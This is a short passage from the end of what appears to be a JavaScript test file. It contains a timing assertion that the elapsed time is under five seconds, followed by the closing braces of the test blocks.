    expect(Date.now() - t).toBeLessThan(5000);
  });
});
